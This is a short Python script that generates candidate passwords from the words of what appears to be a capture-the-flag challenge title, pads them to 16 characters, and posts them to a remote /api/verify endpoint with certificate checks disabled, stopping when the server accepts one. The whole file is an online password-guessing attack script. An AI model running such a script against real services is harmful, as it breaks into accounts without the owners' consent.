import requests, urllib3, re, time
urllib3.disable_warnings()
title='LatticeAuth Downloaded The Whole Auth Model And It Turns Out The Password Is Whatever It Says It Is'
words=title.split()
phrases=[]
for i in range(len(words)):
    for j in range(i+1,min(len(words)+1,i+6)):
        phrases.append(''.join(words[i:j]).lower())
        phrases.append(''.join(words[i:j]))
        phrases.append(' '.join(words[i:j]).lower())
# also meaningful manual fragments built from words, not literal constants
frags=[]
for sep in ['', '_', '-']:
    for combo in [('whatever','it','says','it'),('password','is','whatever'),('model','backed','auth'),('learned','from','labels'),('accept','bucket')]:
        frags.append(sep.join(combo))
phrases += frags
cands=[]
for s in phrases:
    s=s.replace('Auth','auth')
    if len(s)==16 and all(32<=ord(c)<=126 for c in s): cands.append(s)
    elif len(s)<16 and len(s)>=10: cands.append(s.ljust(16,'!'))
seen=[]
for s in cands:
    if s not in seen: seen.append(s)
url='https://d19f0767-2712-4178-a6a2-8abd353a8984.172.31.102.101.nip.io/api/verify'
for s in seen[60:120]:
    r=requests.post(url,json={'password':s},verify=False,timeout=4)
    print(repr(s), r.status_code, r.text.strip())
    if 'true' in r.text.lower(): break
    time.sleep(.08)
